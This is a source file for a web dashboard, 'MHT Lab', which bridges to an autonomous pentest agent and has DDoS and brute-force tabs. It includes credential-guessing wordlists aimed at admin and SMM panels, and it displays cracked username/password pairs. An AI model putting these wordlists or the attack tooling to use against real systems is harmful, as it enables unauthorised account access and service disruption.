function axTrKey(fid, field){ return axLang + '|' + fid + '|' + field; }
function axTrField(fid, field, orig){
  if(axLang === 'en') return orig;
  const k = axTrKey(fid, field);
  return (k in axTr) ? axTr[k] : orig;
}
function axLangPaint(){
  document.querySelectorAll('#axLang button').forEach(b => b.classList.toggle('on', b.dataset.lang === axLang));
}

async function axTranslateFindings(){
  if(axLang !== 'my' || axTrBusy || !axData) return;
  if(axTrFailAt && Date.now() - axTrFailAt < 20000) return;
  const fs = axData.findings || [];
  const need = {};
  fs.forEach(f => {
    ['name', 'summary'].forEach(field => {
      const v = f[field];
      if(!v) return;
      if(axTrKey(f.id, field) in axTr) return;
      need['f' + f.id + '__' + field] = String(v);
    });
  });
  const keys = Object.keys(need);
  if(!keys.length){ axTrErr = ''; return; }
  axTrBusy = true;
  try{
    const r = await post('/api/artex/translate', {texts: need, target: 'my'});
    if(!r.ok){ axTrErr = r.error || 'translate failed'; axTrFailAt = Date.now(); }
    else {
      axTrErr = ''; axTrFailAt = 0;
      fs.forEach(f => {
        ['name', 'summary'].forEach(field => {
          const k = 'f' + f.id + '__' + field;
          if(r.texts && typeof r.texts[k] === 'string' && r.texts[k].trim()) axTr[axTrKey(f.id, field)] = r.texts[k];
        });
      });
      axRender(axData);
    }
  }catch(e){ axTrErr = 'translate error'; axTrFailAt = Date.now(); }
  finally{ axTrBusy = false; }
}

async function axTranslateModal(){
  if(axLang !== 'my' || !axModalData || axTrBusy) return;
  if(axTrFailAt && Date.now() - axTrFailAt < 20000) return;
  const {fid, f, binds} = axModalData;
  const need = {};
  ['name', 'summary', 'report', 'evidence', 'counterevidence', 'confidence_rationale'].forEach(field => {
    const v = f[field];
    if(!v) return;
    if(axTrKey(fid, field) in axTr) return;
    need[field] = String(v);
  });
  (binds || []).forEach(b => {
    if(!b.note) return;
    if(axTrKey(fid, 'note_' + b.id) in axTr) return;
    need['note_' + b.id] = String(b.note);
  });
  if(!Object.keys(need).length){ if(axModalSignature() !== axModalSig) axPaintModal(); return; }
  axTrBusy = true;
  axPaintModal();
  try{
    const r = await post('/api/artex/translate', {texts: need, target: 'my'});
    if(!r.ok){ axTrErr = r.error || 'translate failed'; axTrFailAt = Date.now(); }
    else {
      axTrErr = ''; axTrFailAt = 0;
      Object.keys(need).forEach(k => {
        const v = r.texts && r.texts[k];
        if(typeof v === 'string' && v.trim()) axTr[axTrKey(fid, k)] = v;
      });
    }
  }catch(e){ axTrErr = 'translate error'; axTrFailAt = Date.now(); }
  finally{ axTrBusy = false; }
  if(axModalData && axModalData.fid === fid && axModalSignature() !== axModalSig) axPaintModal();
}

$('axLang').onclick = async (ev) => {
  const b = ev.target.closest('button[data-lang]');
  if(!b) return;
  axLang = b.dataset.lang === 'my' ? 'my' : 'en';
  localStorage.setItem('axLang', axLang);
  axTrFailAt = 0; axTrErr = '';
  axLangPaint();
  if(axData) axRender(axData);
  if(axModalData) axPaintModal();
  if(axLang === 'my'){ await axTranslateFindings(); if(axModalData) axTranslateModal(); }
};
axLangPaint();

function esc(s){
  return String(s == null ? '' : s).replace(/[&<>"']/g, c => (
    {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]
  ));
}

function axConsoleUrl(){
  const saved = (localStorage.getItem('artex_console') || '').trim();
  const pub = (axData && axData.status && axData.status.public_url) || '';
  const isLocal = u => /^https?:\/\/(127\.0\.0\.1|localhost)(:\d+)?(\/|$)/i.test(u);
  const onLocal = /^(127\.0\.0\.1|localhost)$/i.test(location.hostname);
  // a loopback URL saved on this machine is useless from a remote dashboard
  if(saved && (onLocal || !isLocal(saved) || !pub)) return saved;
  return pub || 'http://127.0.0.1:8787';
}

function axSyncInputs(){
  const c = $('axConsole');
  if(document.activeElement !== c) c.value = axConsoleUrl();
  if(!$('axUrl').value && $('url').value) $('axUrl').value = $('url').value;
  $('axOpen').href = axConsoleUrl();
}

function axPaintPill(s){
  s = s || {};
  $('axDot').className = 'live' + (s.online && s.authenticated ? ' on' : '');
  $('axTxt').textContent = s.online
    ? ('artex ' + (s.authenticated ? 'on' : (s.initialized ? 'auth' : 'setup')))
    : 'artex off';
}

let axLiveBusy = false, axLiveSig = '', axLiveFor = '';
function axLivePick(ts){
  if(!ts || !ts.length) return null;
  if(axSel){ const s = ts.find(t => String(t.id) === String(axSel)); if(s) return s; }
  return ts.find(t => t.status === 'running' && !t.paused)
      || ts.find(t => t.status === 'running')
      || ts.find(t => t.status === 'created')
      || ts[0];
}
async function axSyncLive(ts){
  const t = axLivePick(ts);
  const head = $('axLiveTask'), box = $('axLive');
  if(!head || !box) return;
  if(!t){ head.textContent = '—'; if(box.dataset.init !== '1'){ box.innerHTML = '<div style="color:var(--dim)">no running task</div>'; box.dataset.init = '1'; } return; }
  const tid = String(t.id);
  head.innerHTML = `<span style="color:var(--green2)">#${esc(tid)}</span> ${esc(t.paused ? 'paused' : t.status)} · ${esc((t.name || '').slice(0, 44))}`;
  if(axLiveBusy) return;
  axLiveBusy = true;
  try{
    const r = await apiFetch('/api/artex/tasks/' + encodeURIComponent(tid) + '/activity?limit=150');
    const d = await r.json();
    if(!d || !d.ok) return;
    const items = d.items || [];
    const sig = tid + '|' + items.length + '|' + (items.length ? items[items.length - 1].seq : 0);
    if(sig === axLiveSig) return;
    axLiveSig = sig;
    const switched = axLiveFor !== tid;
    axLiveFor = tid;
    const nearBottom = box.scrollHeight - box.scrollTop - box.clientHeight < 48;
    const prevTop = box.scrollTop;
    box.innerHTML = items.length ? items.map(a => {
      const cls = a.is_error ? 'err' : (a.kind === 'tool_use' ? 'tool' : ((a.kind === 'result' || a.kind === 'round') ? 'res' : (a.kind === 'text' ? '' : 'sys')));
      const tsShort = String(a.ts || '').replace('T', ' ').slice(11, 19);
      return `<div class="ax-live-row ${cls}"><span class="ax-live-ts">${esc(tsShort)}</span>` +
        (a.worker ? `<span class="ax-live-w">${esc(a.worker)}</span>` : '') +
        `<span class="ax-live-t">${esc(a.text || '')}</span></div>`;
    }).join('') : '<div style="color:var(--dim)">waiting for the agent to start…</div>';
    box.scrollTop = (switched || nearBottom) ? box.scrollHeight : prevTop;
  }catch(e){}
  finally{ axLiveBusy = false; }
}

function axRender(d){
  axData = d;
  const s = d.status || {};
  axPaintPill(s);
  let chips = '';
  chips += `<div class="code">engine <b style="color:${s.online ? 'var(--green)' : 'var(--red)'}">${s.online ? 'online' : 'offline'}</b></div>`;
  if(s.version) chips += `<div class="code">ver <b>${esc(s.version)}</b></div>`;
  if(s.online) chips += `<div class="code">auth <b style="color:${s.authenticated ? 'var(--green)' : 'var(--amber)'}">${s.authenticated ? 'ok' : (s.initialized ? 'locked' : 'setup')}</b></div>`;
  if(s.authenticated){
    chips += `<div class="code">llm <b style="color:${s.llm_configured === true ? 'var(--green)' : (s.llm_configured === false ? 'var(--amber)' : 'var(--dim)')}">${s.llm_configured === true ? 'ready' : (s.llm_configured === false ? 'not set' : 'checking')}</b></div>`;
    chips += `<div class="code">mode <b>${esc(s.engine_mode || 'idle')}</b></div>`;
  }
  if(d.tasks) chips += `<div class="code">tasks <b>${d.tasks.length}</b></div>`;
  if(d.findings) chips += `<div class="code">findings <b>${d.findings.length}</b></div>`;
  $('axStatus').innerHTML = chips;
  $('axHint').textContent = s.error ? ('! ' + s.error) : '';

  const ts = d.tasks || [];
  const tasksTop = $('axTasks').scrollTop;
  $('axTasks').innerHTML = ts.length ? ts.map(t => {
    const sev = t.findings || {};
    const total = (sev.critical||0) + (sev.high||0) + (sev.medium||0) + (sev.low||0);
    const running = t.status === 'running' && !t.paused;
    const cls = running ? 'run' : ((t.status === 'done' || t.status === 'failed') ? 'done' : '');
    const canCtl = (t.status === 'running' || t.status === 'paused' || t.paused);
    const act = (canCtl
      ? `<button class="btn-sm ax-act" data-ctl="${esc(t.id)}" data-act="${t.paused ? 'resume' : 'pause'}">${t.paused ? 'resume' : 'pause'}</button>`
      : '') + `<button class="btn-sm ax-act ax-del" data-del="${esc(t.id)}" title="delete task">delete ✕</button>`;
    return `<div class="ax-task ${cls}${axSel === t.id ? ' sel' : ''}" data-tid="${esc(t.id)}">` +
      `<span class="ax-id">#${esc(t.id)}</span> <span class="ax-st">${esc(t.paused ? 'paused' : t.status)}</span> ${esc(t.name)}` +
      (total ? ` <span style="color:var(--red)">· ${total} finding${total > 1 ? 's' : ''}</span>` : '') +
      (t.in_flight ? ` <span style="color:var(--green)">· ${t.in_flight} worker</span>` : '') +
      act + `</div>`;
  }).join('') : '<div>no tasks yet — launch one from the left</div>';
  $('axTasks').scrollTop = tasksTop;

  const fs = d.findings || [];
  const findTop = $('axFindings').scrollTop;
  $('axFindings').innerHTML = fs.length ? fs.map(f => {
    const sev = f.severity || 'low';
    const asset = (f.assets && f.assets.length) ? ' — ' + esc(f.assets.join(', ')) : '';
    const nm = axTrField(f.id, 'name', f.name);
    const sm = axTrField(f.id, 'summary', f.summary || '');
    const creds = (f.creds || []).map(c => `<div class="ax-cred">✔ ${esc(c.user)} : ${esc(c.pass)}` +
      (c.why ? `<span class="ax-cred-why">${esc(c.why)}</span>` : '') + `</div>`).join('');
    return `<div class="ax-finding clickable" data-fid="${esc(f.id)}"><span class="ax-sev ${esc(sev)}">[${esc(sev)}]</span> ${esc(nm)}${asset}<span class="ax-more">› details</span>` +
      (sm ? `<div class="ax-sum">${esc(sm)}</div>` : '') + creds + `</div>`;
  }).join('') + (axLang === 'my' && axTrErr ? `<div class="ax-trnote">! ${esc(axTrErr)}</div>` : '') : '<div>no findings yet</div>';
  $('axFindings').scrollTop = findTop;
  axSyncLive(ts);
}

async function axPoll(){
  if(axBusy) return;
  axBusy = true;
  try{
    const q = axSel ? ('?task=' + encodeURIComponent(axSel)) : '';
    const r = await apiFetch('/api/artex/overview' + q);
    const d = await r.json();
    axRender(d);
    if(axLang === 'my'){ await axTranslateFindings(); if(axModalData) axTranslateModal(); }
    axSyncInputs();
  }catch(e){
    $('axStatus').innerHTML = '<div class="code">artex <b style="color:var(--red)">bridge error</b></div>';
  }finally{ axBusy = false; }
}

async function axStatusLight(){
  try{
    const s = await (await apiFetch('/api/artex/status')).json();
    axPaintPill(s);
  }catch(e){}
}

$('axConsole').onchange = () => {
  localStorage.setItem('artex_console', $('axConsole').value.trim());
  axSyncInputs();
};
$('axRefresh').onclick = () => axPoll();
$('url').addEventListener('input', () => { if(tab !== 'artex') $('axUrl').value = $('url').value; });
$('axUrl').addEventListener('input', () => { $('url').value = $('axUrl').value; });

$('axTasks').onclick = async (ev) => {
  const del = ev.target.closest('[data-del]');
  if(del){
    ev.stopPropagation();
    const id = del.dataset.del;
    if(!confirm('Task #' + id + ' ကို delete လုပ်မလား?\n\nTask ရဲ့ findings / traffic / logs အားလုံး ပျက်သွားမယ် — ပြန်မရနိုင်ဘူး။')) return;
    del.disabled = true;
    del.textContent = 'deleting…';
    try{
      const r = await apiFetch('/api/artex/tasks/' + encodeURIComponent(id), {method: 'DELETE'});
      const j = await r.json();
      if(!j.ok){ alert(j.error || 'delete failed'); del.disabled = false; del.textContent = 'delete ✕'; return; }
      if(axSel === id) axSel = '';
      await axPoll();
    }catch(e){
      alert('delete error: ' + (e && e.message || e));
      del.disabled = false; del.textContent = 'delete ✕';
    }
    return;
  }
  const btn = ev.target.closest('[data-ctl]');
  if(btn){
    ev.stopPropagation();
    const r = await post('/api/artex/tasks/' + encodeURIComponent(btn.dataset.ctl) + '/control', {action: btn.dataset.act});
    if(!r.ok) alert(r.error || 'control failed');
    axPoll();
    return;
  }
  const row = ev.target.closest('[data-tid]');
  if(row){
    axSel = (axSel === row.dataset.tid) ? '' : row.dataset.tid;
    axPoll();
  }
};

/* ---------------- finding detail modal ---------------- */
function mdToHtml(md){
  const inline = s => esc(s).replace(/\*\*([^*]+)\*\*/g, '<b>$1</b>').replace(/`([^`]+)`/g, '<code>$1</code>');
  const lines = String(md || '').replace(/\r/g, '').split('\n');
  const out = []; let inList = false;
  const closeList = () => { if(inList){ out.push('</ul>'); inList = false; } };
  for(const raw of lines){
    const line = raw.trimEnd();
    if(!line.trim()){ closeList(); continue; }
    let m;
    if((m = line.match(/^#{1,6}\s+(.*)$/))){ closeList(); out.push('<div class="h">' + inline(m[1]) + '</div>'); }
    else if((m = line.match(/^\s*[-*]\s+(.*)$/)) || (m = line.match(/^\s*\d+\.\s+(.*)$/))){ if(!inList){ out.push('<ul>'); inList = true; } out.push('<li>' + inline(m[1]) + '</li>'); }
    else { closeList(); out.push('<div>' + inline(line) + '</div>'); }
  }
  closeList();
  return out.join('');
}

function axCloseModal(){ $('axModal').hidden = true; }
$('axmClose').onclick = axCloseModal;
$('axModal').onclick = (ev) => { if(ev.target === $('axModal')) axCloseModal(); };
document.addEventListener('keydown', (ev) => { if(ev.key === 'Escape' && !$('axModal').hidden) axCloseModal(); });

async function axLoadBindBodies(fid, binds){
  (binds || []).forEach(async b => {
    try{
      const r = await (await apiFetch('/api/artex/findings/' + encodeURIComponent(fid) + '/traffic/' + encodeURIComponent(b.id))).json();
      const host = Array.from($('axmBody').querySelectorAll('.ax-bind-body')).find(x => x.dataset.bid === String(b.id));
      if(!host) return;
      if(!r.ok){ host.innerHTML = `<div class="lbl" style="color:var(--red)">! ${esc(r.error || 'load failed')}</div>`; return; }
      const det = r.detail || {};
      const req = (det.request && det.request.content) || '';
      const res = (det.response && det.response.content) || '';
      host.innerHTML = `<div class="lbl">request body</div><pre>${esc(req || '—')}</pre><div class="lbl">response body</div><pre>${esc(res || '—')}</pre>`;
    }catch(e){}
  });
}

function axModalPending(){
  if(axLang !== 'my' || !axModalData) return false;
  const {fid, f, binds} = axModalData;
  const fields = ['name', 'summary', 'report', 'evidence', 'counterevidence', 'confidence_rationale'];
  if(fields.some(k => f[k] && !(axTrKey(fid, k) in axTr))) return true;
  return (binds || []).some(b => b.note && !(axTrKey(fid, 'note_' + b.id) in axTr));
}

function axModalSignature(){
  if(!axModalData) return '';
  const {fid, f, binds} = axModalData;
  let cnt = 0;
  ['name', 'summary', 'report', 'evidence', 'counterevidence', 'confidence_rationale'].forEach(k => { if(axTrKey(fid, k) in axTr) cnt++; });
  (binds || []).forEach(b => { if(axTrKey(fid, 'note_' + b.id) in axTr) cnt++; });
  return [fid, axLang, axModalPending() ? 1 : 0, (axLang === 'my' ? axTrErr : ''), cnt].join('|');
}

function axPaintModal(){
  if(!axModalData) return;
  const modalEl = $('axModal');
  const prevModalTop = modalEl.scrollTop;
  const prevMd = $('axmBody').querySelector('.ax-md');
  const prevMdTop = prevMd ? prevMd.scrollTop : 0;
  const prevBoxes = Array.from($('axmBody').querySelectorAll('.ax-box')).map(x => x.scrollTop);
  const {fid, f, binds} = axModalData;
  const T = (field, v) => axTrField(fid, field, v);
  const sev = (f.severity || 'low').toLowerCase();
  $('axmTitle').innerHTML = `<span class="ax-sev ${esc(sev)}">[${esc(sev)}]</span> ${esc(T('name', f.name || 'finding'))}`;
  const chips = [];
  chips.push(`status <b>${esc(f.status || '—')}</b>`);
  if(f.vulnclass) chips.push(`class <b>${esc(f.vulnclass)}</b>`);
  if(f.verification_status) chips.push(`verified <b style="color:${f.verification_status === 'verified' ? 'var(--green)' : 'var(--dim)'}">${esc(f.verification_status)}</b>`);
  if(f.poe_level != null) chips.push(`poe <b>${esc(f.poe_level)}</b>`);
  if(f.traffic_count != null) chips.push(`traffic <b>${esc(f.traffic_count)}</b>`);
  if(f.report_state && f.report_state !== 'none') chips.push(`report <b>${esc(f.report_state)}</b>`);
  if(f.task_id) chips.push(`task <b>#${esc(f.task_id)}</b>`);
  if(f.ts) chips.push(`time <b>${esc(f.ts)}</b>`);
  let pending = axModalPending();
  $('axmMeta').innerHTML = chips.map(c => `<div class="code">${c}</div>`).join('') +
    (pending ? '<div class="code" style="color:var(--amber)">ဘာသာပြန်နေသည်…</div>' : '') +
    (axTrErr && axLang === 'my' ? `<div class="code" style="color:var(--red)">${esc(axTrErr)}</div>` : '');
  const parts = [];
  const assets = (f.assets || []).map(a => a.label || a.value || a.url || a.host || '').filter(Boolean);
  if(assets.length) parts.push(`<div class="ax-sec"><h3>assets</h3><div class="ax-box">${esc(assets.join('\n'))}</div></div>`);
  const creds = (f.creds || []);
  if(creds.length) parts.push(`<div class="ax-sec"><h3>credentials — အလုပ်လုပ်တဲ့ username / password (${creds.length})</h3><div class="ax-credbox">` +
    creds.map(c => `<div class="ax-credrow"><span style="color:var(--green)">✔</span> <b>${esc(c.user)}</b><span class="ax-cred-sep">/</span><b>${esc(c.pass)}</b>` +
      (c.why ? `<span class="ax-cred-why">${esc(c.why)}</span>` : '') +
      (c.binding ? `<span class="ax-cred-bid">traffic #${esc(c.binding)}</span>` : '') + `</div>`).join('') +
    `</div></div>`);
  if(f.summary) parts.push(`<div class="ax-sec"><h3>summary</h3><div class="ax-box">${esc(T('summary', f.summary))}</div></div>`);
  if(f.report) parts.push(`<div class="ax-sec"><h3>report</h3><div class="ax-md">${mdToHtml(T('report', f.report))}</div></div>`);
  else parts.push(`<div class="ax-sec"><h3>report</h3><div class="ax-box">report မရှိသေးပါ</div></div>`);
  if(f.evidence) parts.push(`<div class="ax-sec"><h3>evidence</h3><div class="ax-box">${esc(T('evidence', f.evidence))}</div></div>`);
  if(f.counterevidence) parts.push(`<div class="ax-sec"><h3>counterevidence</h3><div class="ax-box">${esc(T('counterevidence', f.counterevidence))}</div></div>`);
  if(f.confidence_rationale) parts.push(`<div class="ax-sec"><h3>confidence rationale</h3><div class="ax-box">${esc(T('confidence_rationale', f.confidence_rationale))}</div></div>`);
  parts.push(`<div class="ax-sec"><h3>bound traffic (${binds.length})</h3>` + (binds.length ? binds.map(b => {
    const s = b.snapshot || {};
    const role = (b.role || 'supporting').toLowerCase();
    const stc = (s.status != null && s.status < 400) ? 'var(--green2)' : 'var(--red)';
    const note = T('note_' + b.id, b.note || '');
    return `<div class="ax-bind" data-bid="${esc(b.id)}">` +
      `<div class="ax-bind-head"><span class="ax-role ${esc(role)}">${esc(role)}</span><b>${esc(s.method || '')}</b> <span style="word-break:break-all">${esc(s.url || '')}</span> <span style="color:${stc}">${esc(s.status != null ? s.status : '')}</span> <span style="color:var(--dim)">${esc(s.resp_len != null ? s.resp_len + 'B' : '')}</span></div>` +
      (note ? `<div style="color:var(--dim);font-size:11px;margin-top:4px">${esc(note)}</div>` : '') +
      `<div class="ax-bind-body" data-bid="${esc(b.id)}"></div></div>`;
  }).join('') : '<div class="ax-box">bound traffic မရှိပါ</div>') + `</div>`);
  $('axmBody').innerHTML = parts.join('');
  modalEl.scrollTop = prevModalTop;
  const md2 = $('axmBody').querySelector('.ax-md');
  if(md2) md2.scrollTop = prevMdTop;
  Array.from($('axmBody').querySelectorAll('.ax-box')).forEach((x, i) => { if(prevBoxes[i] != null) x.scrollTop = prevBoxes[i]; });
  axLoadBindBodies(fid, binds);
  axModalSig = axModalSignature();
}

async function axOpenFinding(fid){
  const modal = $('axModal');
  axModalData = null;
  $('axmTitle').innerHTML = '<span style="color:var(--dim)">loading finding #' + esc(fid) + '…</span>';
  $('axmMeta').innerHTML = ''; $('axmBody').innerHTML = '';
  modal.hidden = false;
  modal.scrollTop = 0; axModalSig = '';
  try{
    const [d, t] = await Promise.all([
      (await apiFetch('/api/artex/findings/' + encodeURIComponent(fid))).json(),
      (await apiFetch('/api/artex/findings/' + encodeURIComponent(fid) + '/traffic')).json()
    ]);
    if(!d.ok){ $('axmTitle').textContent = '! ' + (d.error || 'finding load failed'); return; }
    const binds = (t && t.ok === false) ? [] : (t.bindings || []);
    axModalData = {fid: String(fid), f: d.finding || {}, binds};
    axPaintModal();
    if(axLang === 'my') axTranslateModal();
  }catch(e){
    $('axmTitle').textContent = '! finding load error';
  }
}
$('axFindings').onclick = (ev) => {
  const row = ev.target.closest('[data-fid]');
  if(row) axOpenFinding(row.dataset.fid);
};

function axLaunchSay(html){
  const m = $('axLaunchMsg');
  if(!m) return;
  m.innerHTML = html || '';
  m.style.display = html ? 'block' : 'none';
}
async function axLaunchTask(){
  const url = ($('axUrl').value.trim() || $('url').value.trim());
  if(!url){ axLaunchSay('<span style="color:var(--red)">! Target URL ထည့်ပါ</span>'); alert('Target URL ထည့်ပါ'); return; }
  axLaunchSay('launching…');
  $('axLaunch').disabled = true;
  try{
    const res = await post('/api/artex/tasks', {
      url: url,
      name: $('axName').value.trim(),
      goal: $('axGoal').value.trim(),
      timeout_seconds: +$('axTimeout').value || 0,
      seed_first_intent: $('axSeed').checked
    });
    if(!res || !res.ok){
      const e = (res && res.error) || 'launch failed';
      axLaunchSay('<span style="color:var(--red)">! ' + esc(e) + '</span>');
      alert(e);
      return;
    }
    const tid = (res.task && res.task.id) || '?';
    const nm = (res.task && res.task.name) || url;
    axLaunchSay('<span style="color:var(--green)">✔ task #' + esc(tid) + ' ဖန်တီးပြီ — ' + esc(nm) + '</span>');
    $('axGoal').value = '';
    axSel = '';
    await axPoll();
  }catch(e){
    axLaunchSay('<span style="color:var(--red)">! ' + esc(String(e && e.message || e)) + '</span>');
    alert('launch error: ' + (e && e.message || e));
  }finally{ $('axLaunch').disabled = false; }
}
$('axLaunch').onclick = axLaunchTask;
['axUrl','axName','axTimeout','axGoal'].forEach(id => {
  const el = $(id);
  if(el) el.addEventListener('keydown', ev => {
    if(ev.key === 'Enter' && !ev.shiftKey){ ev.preventDefault(); axLaunchTask(); }
  });
});

/* ---------------- auth: Google sign-in (Firebase) + admin approval ---------------- */
function showGate(mode, email){
  $('authGate').hidden = false;
  $('googleBtn').style.display = mode === 'login' ? '' : 'none';
  $('authRefresh').style.display = mode === 'login' ? 'none' : '';
  $('authOut').style.display = mode === 'login' ? 'none' : '';
  $('authWho').textContent = email || '';
  const msg = $('authMsg');
  if(mode === 'login') msg.textContent = 'ဆက်သုံးရန် Google (Gmail) account နဲ့ sign in လုပ်ပါ။';
  else if(mode === 'pending') msg.textContent = 'ခွင့်ပြုချက် စောင့်နေသည် — admin အတည်ပြုပေးမှ သုံးလို့ရမယ်။ အတည်ပြုပြီးရင် refresh နှိပ်ပါ။';
  else msg.textContent = 'ဒီ account ကို ခွင့်ပြုထားခြင်း မရှိပါ။ admin ကို ဆက်သွယ်ပါ။';
}

$('googleBtn').onclick = async () => {
  if(!fbAuth){ location.reload(); return; }
  try{
    const prov = new firebase.auth.GoogleAuthProvider();
    prov.setCustomParameters({prompt: 'select_account'});
    await fbAuth.signInWithPopup(prov);
  }catch(e){
    try{ await fbAuth.signInWithRedirect(new firebase.auth.GoogleAuthProvider()); }
    catch(e2){ alert('Google sign-in failed: ' + (e2.message || e)); }
  }
};
$('authRefresh').onclick = () => location.reload();
$('authOut').onclick = async () => { try{ await fbAuth.signOut(); }catch(e){} location.reload(); };
function acctClose(){ $('acctMenu').hidden = true; }
$('acctBtn').onclick = (ev) => { ev.stopPropagation(); $('acctMenu').hidden = !$('acctMenu').hidden; };
document.addEventListener('click', (ev) => { if(!ev.target.closest('.acct')) acctClose(); });
$('acctMember').onclick = () => { acctClose(); showTab('members'); };
$('acctSignOut').onclick = async () => { acctClose(); try{ await fbAuth.signOut(); }catch(e){} localStorage.removeItem('lab_token'); location.reload(); };

function startApp(){
  if(window.__started) return;
  window.__started = true;
  setInterval(() => { if(tab === 'artex') axPoll(); else axStatusLight(); }, 4000);
  axStatusLight();
  axSyncInputs();
  poll();
  /* deep link: #ddos / #brute / #artex / #members */
  const h = (location.hash || '').replace('#', '');
  const el = h && document.querySelector('.tab[data-tab="' + h + '"]');
  if(el && el.style.display !== 'none') el.click();
}

async function authBoot(){
  let cfg = {enabled: false};
  try{ cfg = await (await fetch('/api/auth/config')).json(); }catch(e){}
  if(!cfg.enabled){ startApp(); return; }      // Firebase not configured → legacy access-token mode
  fbEnabled = true; fbCfg = cfg.firebase;
  try{
    await loadScript('https://www.gstatic.com/firebasejs/10.12.2/firebase-app-compat.js');
    await loadScript('https://www.gstatic.com/firebasejs/10.12.2/firebase-auth-compat.js');
    firebase.initializeApp(fbCfg);
    fbAuth = firebase.auth();
    let authResolved = false;
    setTimeout(() => { if(!authResolved){ showGate('login'); } }, 8000);
    fbAuth.onAuthStateChanged(async user => {
      authResolved = true;
      fbUser = user || null;
      if(!user){ showGate('login'); return; }
      let j = {};
      try{ const r = await apiFetch('/api/auth/me'); j = await r.json(); }catch(e){}
      const u = j.user || {};
      const st = u.status || 'pending';
      if(st === 'approved'){
        $('authGate').hidden = true;
        $('token').style.display = 'none';
        $('userChip').style.display = '';
        if(u.picture) $('userPic').src = u.picture;
        if(u.role === 'admin') $('acctMember').style.display = '';
        startApp();
        if(location.hash === '#members' && u.role === 'admin') showTab('members');
      } else {
        showGate(st === 'rejected' ? 'rejected' : 'pending', u.email || user.email || '');
      }
    });
  }catch(e){
    startApp();   // SDK blocked → fall back to the access-token field
  }
}

/* ---------------- members (admin only) ---------------- */
async function mLoad(){
  try{
    const r = await apiFetch('/api/admin/members');
    const d = await r.json();
    if(!d.ok){ $('mList').innerHTML = '<div class="hint">! ' + esc(d.error || 'error') + '</div>'; return; }
    mData = d; mRender();
  }catch(e){
    $('mList').innerHTML = '<div class="hint">! members load failed</div>';
  }
}

function mRender(){
  const c = mData.counts || {};
  $('mCountPending').textContent = c.pending || 0;
  $('mCountApproved').textContent = c.approved || 0;
  $('mCountRejected').textContent = c.rejected || 0;
  const admins = mData.admins || [];
  const list = mData.members || [];
  const label = {approved: 'ခွင့်ပြုပြီး', pending: 'စောင့်ဆိုင်းဆဲ', rejected: 'ပယ်ထား'};
  $('mList').innerHTML = list.length ? list.map(m => {
    const st = m.status || 'pending';
    const isAdmin = m.role === 'admin' || admins.indexOf(m.email) >= 0;
    const nm = esc(m.name || m.email);
    return '<div class="mrow">' +
      '<div class="top"><div>' +
        '<div class="nm">' + nm + (isAdmin ? '<span class="badge">✓ Admin</span>' : '') + '</div>' +
        (m.name ? '<div class="em">' + esc(m.email) + '</div>' : '') +
      '</div><span class="mst ' + st + '">' + (label[st] || st) + '</span></div>' +
      '<div class="acts">' +
        '<button class="btn-sm approve" data-mact="approve" data-mem="' + esc(m.email) + '">ခွင့်ပြုမည်</button>' +
        (isAdmin ? '' : '<button class="btn-sm reject" data-mact="reject" data-mem="' + esc(m.email) + '">ပယ်မည်</button>') +
      '</div>' +
    '</div>';
  }).join('') : '<div class="hint">member မရှိသေးပါ</div>';
}

$('mAddBtn').onclick = async () => {
  const email = $('mAddEmail').value.trim();
  if(!email) return;
  const d = await post('/api/admin/members', {email: email});
  if(!d.ok){ alert(d.error || 'failed'); return; }
  $('mAddEmail').value = '';
  mLoad();
};
$('mList').onclick = async (ev) => {
  const b = ev.target.closest('[data-mact]');
  if(!b) return;
  b.disabled = true;
  const d = await post('/api/admin/members/' + encodeURIComponent(b.dataset.mem) + '/' + b.dataset.mact, {});
  if(!d.ok) alert(d.error || 'failed');
  mLoad();
};

authBoot();
</script>
</body>
</html>"""


WORDLISTS = {
    "passwords": """123456
password
12345678
qwerty
123456789
12345
1234
111111
1234567
dragon
123123
baseball
abc123
football
monkey
letmein
shadow
master
666666
qwertyuiop
123321
mustang
1234567890
michael
654321
superman
1qaz2wsx
7777777
121212
000000
qazwsx
123qwe
killer
trustno1
jordan
jennifer
zxcvbnm
asdfgh
hunter
buster
soccer
harley
batman
andrew
tigger
sunshine
iloveyou
2000
charlie
robert
thomas
hockey
ranger
daniel
starwars
klaster
112233
george
computer
michelle
jessica
pepper
1111
zxcvbn
555555
11111111
131313
freedom
777777
pass
maggie
159753
aaaaaa
ginger
princess
joshua
cheese
amanda
summer
love
ashley
nicole
chelsea
biteme
matthew
access
yankees
987654321
dallas
austin
thunder
taylor
matrix
admin
admin123
root
toor
test
guest
user
demo
panel
perfectpanel
smm
socialfast""",
    "users": """admin
administrator
root
superadmin
manager
support
test
demo
user
guest
moehtetthar5""",
}


# ---------------------------------------------------------------- ARTEX bridge
# ARTEX (autonomous pentest console, default 127.0.0.1:8787) runs next to
# MHT Lab. This bridge is server-side: the ARTEX admin JWT never reaches the
# browser, and every route below stays behind the same LAB_TOKEN gate.
ARTEX_URL = os.environ.get("ARTEX_URL", "http://127.0.0.1:8787").rstrip("/")
ARTEX_PUBLIC_URL = (os.environ.get("ARTEX_PUBLIC_URL", "").strip() or ARTEX_URL).rstrip("/")
ARTEX_USER = os.environ.get("ARTEX_USER", "ARTEX")
ARTEX_PASSWORD = os.environ.get("ARTEX_PASSWORD", "")
ARTEX_TOKEN = os.environ.get("ARTEX_TOKEN", "").strip()
ARTEX_TIMEOUT = float(os.environ.get("ARTEX_TIMEOUT", "6"))

# Finding translation (EN <-> Burmese) through an OpenAI-compatible LLM endpoint.
TRANSLATE_BASE_URL = os.environ.get("TRANSLATE_BASE_URL", "https://api.xpiki.com/v1").rstrip("/")
TRANSLATE_API_KEY = os.environ.get("TRANSLATE_API_KEY", "").strip()
TRANSLATE_MODEL = os.environ.get("TRANSLATE_MODEL", "claude-haiku-5-5").strip()
_TR_CACHE = {}
_TR_LOCK = threading.Lock()


def _translate_texts(texts, target="my"):
    """Translate a {key: text} dict via chat completions; returns (dict|None, err).

    Results are cached in memory keyed by (target, source text) so toggling the
    language or re-opening a finding never pays for the same translation twice.
    """
    out, todo = {}, {}
    for k, v in texts.items():
        if not isinstance(v, str) or not v.strip():
            out[k] = v
            continue
        with _TR_LOCK:
            hit = _TR_CACHE.get((target, v))
        if hit is not None:
            out[k] = hit
        else:
            todo[k] = v
    if not todo:
        return out, ""
    if not TRANSLATE_API_KEY:
        return None, "translation key not configured (set TRANSLATE_API_KEY)"
    lang_name = {"my": "Burmese (မြန်မာဘာသာ)", "en": "English"}.get(target, target)
    sys_prompt = (
        "You are a precise technical translator for security assessment reports. "
        "Translate every string value in the given JSON object into natural %s. "
